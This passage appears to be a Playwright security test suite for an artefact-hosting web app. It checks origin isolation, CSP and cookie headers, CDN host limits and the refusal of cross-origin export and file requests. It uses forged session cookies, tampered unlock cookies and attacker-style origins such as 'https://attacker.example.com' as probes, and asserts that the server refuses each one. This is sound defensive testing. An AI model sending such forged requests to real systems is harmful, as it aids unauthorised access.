      expect((await context.request.get(`${APP_URL}${p}`)).status(), p).toBe(404);
    }

    // The app, its APIs and the Host-Shell render APIs are NEVER served from an artefact host.
    for (const p of ['/', '/api/v1/me', '/mcp', '/auth/dev/login', `/_r/${art.id}/_auth/me`, `/_r/${art.id}/_db/stats`, '/_auth/me', '/_db/stats']) {
      expect((await context.request.get(`${artOrigin}${p}`)).status(), `${artOrigin}${p}`).toBe(404);
    }

    // Unknown names under the artefact domain are dead ends.
    for (const host of [
      `${E2E_SCHEME}://${E2E_ARTEFACT_DOMAIN}:${E2E_GATEWAY_PORT}`,
      `${E2E_SCHEME}://evil.${E2E_ARTEFACT_DOMAIN}:${E2E_GATEWAY_PORT}`,
      // (non-canonical uppercase UUID labels are covered by internal/pkg/renderhost tests:
      //  URL parsing lowercases hostnames before a request is ever sent)
      `${E2E_SCHEME}://x.${art.id}.${E2E_ARTEFACT_DOMAIN}:${E2E_GATEWAY_PORT}`,
    ]) {
      expect((await context.request.get(`${host}/t/public/`)).status(), host).toBe(404);
      expect((await context.request.get(`${host}/api/v1/me`)).status(), host).toBe(404);
    }

    // The app is never frameable and may only frame artefact origins.
    const appRes = await context.request.get(`${APP_URL}/`);
    const appCsp = appRes.headers()['content-security-policy'] || '';
    expect(appCsp).toContain("frame-ancestors 'none'");
    expect(appCsp).toContain(`frame-src ${E2E_SCHEME}://*.${E2E_ARTEFACT_DOMAIN}:${E2E_GATEWAY_PORT};`);
    expect(appRes.headers()['x-frame-options']).toBe('DENY');
    // The SPA never trusts the library host and never evaluates code.
    expect(appCsp).not.toContain('cdn.');
    expect(appCsp).not.toContain("'unsafe-eval'");
    expect(appCsp).not.toContain("'wasm-unsafe-eval'");
  });

  test('IMMUTABLE: the shared library host cdn.<artefact domain> serves only static libraries (GET/HEAD, no cookies, no artefact content, no /t/ or /_r/)', async ({
    page,
    context,
  }) => {
    await loginContext(context, ALICE);
    const marker = 'CDN_MUST_NEVER_SERVE_THIS_' + Date.now();
    const art = await createArtefactAPI(context, tracker, {
      kind: 'code',
      title: 'SEC_CDN',
      files: [{ path: 'index.html', mime_type: 'text/html', content: `<!doctype html><html><head></head><body><p>${marker}</p></body></html>` }],
    });
    await page.goto(`${APP_URL}/a/${art.id}`, { waitUntil: 'networkidle' });
    const iframeSrc = await expectArtefactIframe(page, art.id);
    const doc = await context.request.get(iframeSrc);
    expect(doc.status()).toBe(200);
    const html = await doc.text();
    const importMap = /<script type="importmap" data-oa-importmap>(.*?)<\/script>/.exec(html);
    expect(importMap, 'the artefact document carries the CDN import map').not.toBeNull();
    const imports = (JSON.parse(importMap![1]) as { imports: Record<string, string> }).imports;
    const libURL = imports['preact'];
    expect(libURL.startsWith(`${E2E_CDN_ORIGIN}/libs/`)).toBeTruthy();
    for (const u of Object.values(imports)) expect(u.startsWith(`${E2E_CDN_ORIGIN}/libs/`), u).toBeTruthy();

    // 1. Libraries: static, public, cross-origin readable, never cookies (even when the request carries some).
    const libHeaders: Record<string, string>[] = [{}, { Cookie: 'capsilo_session=stolen; oa_csrf=x' }, { Origin: artefactOrigin(art.id) }];
    for (const headers of libHeaders) {
      const lib = await context.request.get(libURL, { headers });
      expect(lib.status()).toBe(200);
      const h = lib.headers();
      expect(h['content-type']).toContain('javascript');
      expect(h['access-control-allow-origin']).toBe('*');
      expect(h['access-control-allow-credentials']).toBeUndefined();
      expect(h['cross-origin-resource-policy']).toBe('cross-origin');
      expect(h['x-content-type-options']).toBe('nosniff');
      expect(h['x-robots-tag']).toContain('noindex');
      expect(h['cache-control']).toContain('immutable');
      expect(h['set-cookie']).toBeUndefined();
    }
    expect((await context.request.head(libURL)).status()).toBe(200);

    // 2. Only GET/HEAD.
    for (const method of ['POST', 'PUT', 'PATCH', 'DELETE']) {
      const res = await context.request.fetch(libURL, { method, data: 'x' });
      expect(res.status(), method).toBe(405);
      expect(res.headers()['set-cookie']).toBeUndefined();
    }

    // 3. Never artefact content, documents, the app, its APIs or the Host-Shell render APIs.
    const artPath = new URL(iframeSrc).pathname;
    for (const p of [
      artPath, `${artPath}index.html`, '/t/public/', '/t/public/index.html', `/libs/${art.id}/index.html`,
      `/_r/${art.id}/_auth/me`, `/_r/${art.id}/_db/stats`, `/_r/${art.id}/_ws`, '/_runtime/artefact.js',
      '/_runtime/libs/mermaid.min.js', '/', '/api/v1/me', '/mcp', '/auth/dev/login', `/a/${art.id}`, '/libs/',
    ]) {
      const res = await context.request.get(`${E2E_CDN_ORIGIN}${p}`);
      expect(res.status(), p).toBe(404);
      expect(await res.text(), p).not.toContain(marker);
      expect(res.headers()['set-cookie'], p).toBeUndefined();
    }
    expect(
      (await context.request.post(`${E2E_CDN_ORIGIN}/_r/${art.id}/_auth/exchange`, { data: { ticket: 'x' } })).status(),
    ).not.toBe(200);

    // 4. Libraries are served from the CDN host only: never from artefact hosts or the app host.
    const libPath = new URL(libURL).pathname;
    expect((await context.request.get(`${artefactOrigin(art.id)}${libPath}`)).status()).toBe(404);
    const appLib = await context.request.get(`${APP_URL}${libPath}`);
    expect(appLib.headers()['content-type'] || '').not.toContain('javascript');

    // 5. The CDN origin is an artefact-domain origin: rejected by the control plane like any artefact.
    expect((await context.request.get(`${APP_URL}/api/v1/artefacts`, { headers: { Origin: E2E_CDN_ORIGIN } })).status()).toBe(403);
    expect(
      (await context.request.post(`${APP_URL}/_r/${art.id}/_auth/exchange`, { headers: { Origin: E2E_CDN_ORIGIN }, data: { ticket: 'x' } })).status(),
    ).toBe(403);
  });

  test('IMMUTABLE: visitor files are served only from the artefact host, sandboxed, and their APIs only answer the Host Shell', async ({
    context,
  }) => {
    await loginContext(context, ALICE);
    const marker = 'VISITOR_FILE_MUST_NEVER_LEAK_' + Date.now();
    const art = await createArtefactAPI(context, tracker, {
      kind: 'code',
      title: 'SEC_VISITOR_FILES',
      files: [{ path: 'index.html', mime_type: 'text/html', content: '<!doctype html><p>files</p>' }],
    });
    const enable = await context.request.put(`${APP_URL}/api/v1/artefacts/${art.id}/visitor-uploads`, { data: { enabled: true } });
    expect(enable.status(), await enable.text()).toBe(200);

    const ticketRes = await context.request.post(`${APP_URL}/api/v1/artefacts/${art.id}/render-ticket`);
    expect(ticketRes.status()).toBe(200);
    const { ticket } = await ticketRes.json();
    const exchange = await context.request.post(`${APP_URL}/_r/${art.id}/_auth/exchange`, { data: { ticket }, headers: { Origin: APP_URL } });
    expect(exchange.status()).toBe(200);
    const session = await exchange.json();
    expect(session.render_origin).toBe(artefactOrigin(art.id));
    const auth = { Authorization: `Bearer ${session.tab_token}` };

    const upload = await context.request.post(`${APP_URL}/_r/${art.id}/_files/notes`, {
      headers: { ...auth, Origin: APP_URL, 'X-OA-File-Name': 'notes.txt', 'Content-Type': 'application/octet-stream' },
      data: Buffer.from(marker),
    });
    expect(upload.status(), await upload.text()).toBe(201);
    expect(upload.headers()['set-cookie']).toBeUndefined();
    const file = await upload.json();
    const filePath = `/t/${session.asset_token}/_files/${file.id}`;

    // 1. On the artefact host: the bytes, sandboxed and never sniffed, never with cookies.
    const served = await context.request.get(`${artefactOrigin(art.id)}${filePath}`);
    expect(served.status()).toBe(200);
    expect(await served.text()).toBe(marker);
    const h = served.headers();
    expect(h['x-content-type-options']).toBe('nosniff');
    expect(h['content-security-policy']).toContain('sandbox');
    expect(h['content-security-policy']).toContain("default-src 'none'");
    expect(h['content-security-policy']).not.toContain('allow-');
    expect(h['cross-origin-resource-policy']).toBe('same-origin');
    expect(h['content-disposition']).toMatch(/^attachment;/);
    expect(h['access-control-allow-origin']).toBeUndefined();
    expect(h['x-robots-tag']).toContain('noindex');
    expect(h['set-cookie']).toBeUndefined();

    // 2. Never from the app host or the CDN host.
    for (const base of [APP_URL, E2E_CDN_ORIGIN]) {
      for (const p of [filePath, `/t/public/_files/${file.id}`, `/_r/${art.id}${filePath}`, `/_r/${art.id}/t/public/_files/${file.id}`]) {
        const res = await context.request.get(`${base}${p}`);
        expect(res.status(), `${base}${p}`).toBe(404);
        expect(await res.text(), `${base}${p}`).not.toContain(marker);
        expect(res.headers()['set-cookie'], `${base}${p}`).toBeUndefined();
      }
    }

    // 3. The file APIs refuse sandboxed, artefact, CDN and foreign origins and cross-site requests.
    const routes: { method: string; path: string }[] = [
      { method: 'POST', path: `/_r/${art.id}/_files/notes` },
      { method: 'GET', path: `/_r/${art.id}/_files/notes` },
      { method: 'GET', path: `/_r/${art.id}/_files/notes/${file.id}` },
      { method: 'DELETE', path: `/_r/${art.id}/_files/notes/${file.id}` },
    ];
    const badHeaders: Record<string, string>[] = [
      { Origin: 'null' },
      { Origin: artefactOrigin(art.id) },
      { Origin: E2E_CDN_ORIGIN },
      { Origin: 'https://evil.example' },
      { Origin: APP_URL, 'Sec-Fetch-Site': 'cross-site' },
    ];
    for (const extra of badHeaders) {
      for (const r of routes) {
        const res = await context.request.fetch(`${APP_URL}${r.path}`, {
          method: r.method,
          headers: { ...auth, ...extra, 'X-OA-File-Name': 'x.txt' },
          data: r.method === 'POST' ? Buffer.from('probe') : undefined,
        });
        expect(res.status(), `${r.method} ${r.path} ${JSON.stringify(extra)}`).toBe(403);
        expect(res.headers()['set-cookie']).toBeUndefined();
      }
    }

    // 4. The file APIs are never served from an artefact host.
    for (const r of routes) {
      const res = await context.request.fetch(`${artefactOrigin(art.id)}${r.path}`, {
        method: r.method,
        headers: { ...auth, Origin: artefactOrigin(art.id) },
        data: r.method === 'POST' ? Buffer.from('probe') : undefined,
      });
      expect(res.status(), `${r.method} ${r.path} on the artefact host`).toBe(404);
    }

    // The refused DELETE left the file in place.
    expect((await context.request.get(`${artefactOrigin(art.id)}${filePath}`)).status()).toBe(200);
  });
  test('IMMUTABLE: export endpoints answer only the app: Origin null, artefact, foreign and cross-site callers get 403 and nothing is recorded', async ({
    context,
  }) => {
    await loginContext(context, ALICE);
    const art = await createArtefactAPI(context, tracker, {
      kind: 'presentation',
      title: 'Export invariants',
      files: [{ path: 'slides.json', content: JSON.stringify({ slides: [{ layout: 'title', title: 'EXPORT-SECRET' }] }) }],
    });
    const base = `${APP_URL}/api/v1/artefacts/${art.id}`;
    const probes = [
      { method: 'POST', path: `${base}/exports`, data: { format: 'pdf' } },
      { method: 'GET', path: `${base}/export.pptx`, data: undefined },
    ];

    // 1. The sandboxed (null), artefact, foreign and cross-site callers are refused with the owner's cookie.
    const refused: Record<string, string>[] = [
      { Origin: 'null' },
      { Origin: artefactOrigin(art.id) },
      { Origin: `${E2E_SCHEME}://anything.${E2E_ARTEFACT_DOMAIN}` },
      { Origin: 'https://attacker.example.com' },
      { 'Sec-Fetch-Site': 'cross-site' },
    ];
    for (const headers of refused) {
      for (const p of probes) {
        const res = await context.request.fetch(p.path, { method: p.method, headers, data: p.data });
        expect(res.status(), `${p.method} ${p.path} ${JSON.stringify(headers)}`).toBe(403);
        expect(res.headers()['set-cookie']).toBeUndefined();
        expect(await res.text()).not.toContain('EXPORT-SECRET');
      }
    }
    const events = (await (await context.request.get(`${base}/events`)).json()) as { items: { action: string }[] };
    expect(events.items.filter((e) => e.action.startsWith('export.')), 'refused exports are never recorded').toEqual([]);

    // 2. The app itself is answered, never cached and never shareable cross-origin.
    for (const p of probes) {
      const res = await context.request.fetch(p.path, { method: p.method, headers: { Origin: APP_URL, 'Sec-Fetch-Site': 'same-origin' }, data: p.data });
      expect(res.status(), `${p.method} ${p.path}`).toBe(200);
      expect(res.headers()['cross-origin-resource-policy']).toBe('same-origin');
      expect(res.headers()['cache-control']).toBe('no-store');
      expect(res.headers()['access-control-allow-origin']).toBeUndefined();
    }

    // 3. The export endpoints are never served from an artefact host or the CDN host.
    for (const host of [artefactOrigin(art.id), E2E_CDN_ORIGIN]) {
      for (const p of probes) {
        const res = await context.request.fetch(`${host}/api/v1/artefacts/${art.id}/${p.path.endsWith('exports') ? 'exports' : 'export.pptx'}`, {
          method: p.method,
          headers: { Origin: host },
          data: p.data,
          maxRedirects: 0,
        });
        expect([403, 404, 405], `${p.method} on ${host}`).toContain(res.status());
        expect(await res.text()).not.toContain('EXPORT-SECRET');
      }
    }
  });
  test('IMMUTABLE: the public-link unlock cookie is the only /_r/* cookie: HttpOnly, Secure, SameSite=Strict, host-only, exchange path only, bound to its artefact and password, never read from sandbox origins', async ({
    context,
    browser,
  }) => {
    await loginContext(context, ALICE);
    const PASSWORD = 'Unlock-Invariant-Password-2026';
    const protectedArtefact = async (title: string) => {
      const art = await createArtefactAPI(context, tracker, {
        kind: 'code',
        title,
        files: [{ path: 'index.html', mime_type: 'text/html', content: `<!doctype html><p>${title}</p>` }],
      });
      const base = `${APP_URL}/api/v1/artefacts/${art.id}`;
      expect((await context.request.put(`${base}/public-access`, { data: { public_access: 'read', org_access: 'none' } })).status()).toBe(200);
      expect((await context.request.put(`${base}/public-password`, { data: { password: PASSWORD } })).status()).toBe(200);
      return art;
    };
    const a = await protectedArtefact('SEC_UNLOCK_A');
    const b = await protectedArtefact('SEC_UNLOCK_B');

    const anon = await browser.newContext({ ignoreHTTPSErrors: true });
    try {
      const setCookies = (res: { headersArray(): { name: string; value: string }[] }) =>
        res.headersArray().filter((h) => h.name.toLowerCase() === 'set-cookie').map((h) => h.value);
      const exchange = (id: string, data: Record<string, string>, headers: Record<string, string> = {}) =>
        anon.request.post(`${APP_URL}/_r/${id}/_auth/exchange`, { data, headers: { Origin: APP_URL, ...headers } });
      const expectCleared = (res: { headersArray(): { name: string; value: string }[] }, id: string, why: string) => {
        const set = setCookies(res);
        expect(set, why).toHaveLength(1);
        expect(set[0], why).toMatch(/^__Secure-capsilo_unlock=;/);
        expect(set[0], why).toContain(`Path=/_r/${id}/_auth/exchange`);
        expect(set[0], why).toMatch(/Max-Age=0/);
      };

      // 1. Failed exchanges set no cookie.
      for (const body of [{}, { password: 'not-the-password-123' }] as Record<string, string>[]) {
        const res = await exchange(a.id, body);
        expect(res.status()).toBe(401);
        expect(setCookies(res)).toEqual([]);
      }

      // 2. A correct password sets exactly one cookie with the locked attributes, never the password.
      const ok = await exchange(a.id, { password: PASSWORD });
      expect(ok.status()).toBe(200);
      const set = setCookies(ok);
      expect(set).toHaveLength(1);
      const attrs = set[0].split(';').map((x) => x.trim());
      expect(attrs[0].startsWith('__Secure-capsilo_unlock=')).toBeTruthy();
      const value = attrs[0].slice('__Secure-capsilo_unlock='.length);
      expect(value.length).toBeGreaterThan(20);
      expect(set[0]).not.toContain(PASSWORD);
      expect(value).not.toContain(PASSWORD);
      const lower = attrs.map((x) => x.toLowerCase());
      expect(lower).toContain('httponly');
      expect(lower).toContain('secure');
      expect(lower).toContain('samesite=strict');
      expect(attrs).toContain(`Path=/_r/${a.id}/_auth/exchange`);
      expect(lower.some((x) => x.startsWith('domain=')), 'host-only: no Domain attribute').toBeFalsy();
      const maxAge = Number((attrs.find((x) => x.toLowerCase().startsWith('max-age=')) || '').split('=')[1]);
      expect(maxAge).toBeGreaterThan(0);
      expect(maxAge).toBeLessThanOrEqual(604800);
      expect(await ok.text()).not.toContain(value);
      const jar = (await anon.cookies(`${APP_URL}/_r/${a.id}/_auth/exchange`)).find((c) => c.name === '__Secure-capsilo_unlock');
      expect(jar?.httpOnly).toBe(true);
      expect(jar?.secure).toBe(true);
      expect(jar?.sameSite).toBe('Strict');
      expect(jar?.domain.startsWith('.')).toBeFalsy();
      expect((await anon.cookies(`${APP_URL}/_r/${a.id}/_auth/me`)).map((c) => c.name)).not.toContain('__Secure-capsilo_unlock');
      expect((await anon.cookies(artefactOrigin(a.id))).map((c) => c.name)).not.toContain('__Secure-capsilo_unlock');
      await anon.clearCookies();
      const withCookie = (v: string) => ({ Cookie: `__Secure-capsilo_unlock=${v}` });

      // 3. No other route or host ever sets a cookie, even when the request carries the unlock cookie.
      for (const url of [
        `${APP_URL}/_r/${a.id}/_auth/me`,
        `${APP_URL}/_r/${a.id}/_db/stats`,
        `${APP_URL}/_r/${a.id}/_files/notes`,
        `${artefactOrigin(a.id)}/t/public/`,
        `${artefactOrigin(a.id)}/_runtime/artefact.js`,
        `${E2E_CDN_ORIGIN}/libs/`,
      ]) {
        const res = await anon.request.get(url, { headers: withCookie(value), maxRedirects: 0 });
        expect(setCookies(res), url).toEqual([]);
      }

      // 4. The cookie alone re-opens artefact A, and only A.
      const reload = await exchange(a.id, {}, withCookie(value));
      expect(reload.status()).toBe(200);
      expect((await reload.json()).anonymous).toBe(true);
      expect(setCookies(reload), 'only a password sets the cookie').toEqual([]);
      const onB = await exchange(b.id, {}, withCookie(value));
      expect(onB.status()).toBe(401);
      expect((await onB.json()).code).toBe('UNAUTHORIZED');
      expectCleared(onB, b.id, 'a cookie of A is refused on B');

      // 5. A tampered cookie is refused.
      const tampered = value.slice(0, 20) + (value[20] === 'A' ? 'B' : 'A') + value.slice(21);
      const forged = await exchange(a.id, {}, withCookie(tampered));
      expect(forged.status()).toBe(401);
      expectCleared(forged, a.id, 'tampered');

      // 6. Sandbox, artefact, CDN, foreign and cross-site callers get 403 even with a valid cookie.
      for (const headers of [
        { Origin: 'null' },
        { Origin: artefactOrigin(a.id) },
        { Origin: E2E_CDN_ORIGIN },
        { Origin: 'https://attacker.example.com' },
        { Origin: APP_URL, 'Sec-Fetch-Site': 'cross-site' },
      ] as Record<string, string>[]) {
        const res = await exchange(a.id, {}, { ...withCookie(value), ...headers });
        expect(res.status(), JSON.stringify(headers)).toBe(403);
        expect(setCookies(res), JSON.stringify(headers)).toEqual([]);
        expect(await res.text()).not.toContain('tab_token');
      }

      // 7. After a password change the old cookie is refused.
      expect((await context.request.put(`${APP_URL}/api/v1/artefacts/${a.id}/public-password`, { data: { password: 'Another-Invariant-Pass-77' } })).status()).toBe(200);
      const stale = await exchange(a.id, {}, withCookie(value));
      expect(stale.status()).toBe(401);
      expect((await stale.json()).code).toBe('UNAUTHORIZED');
      expectCleared(stale, a.id, 'old password');
    } finally {
      await anon.close();
    }
  });
});
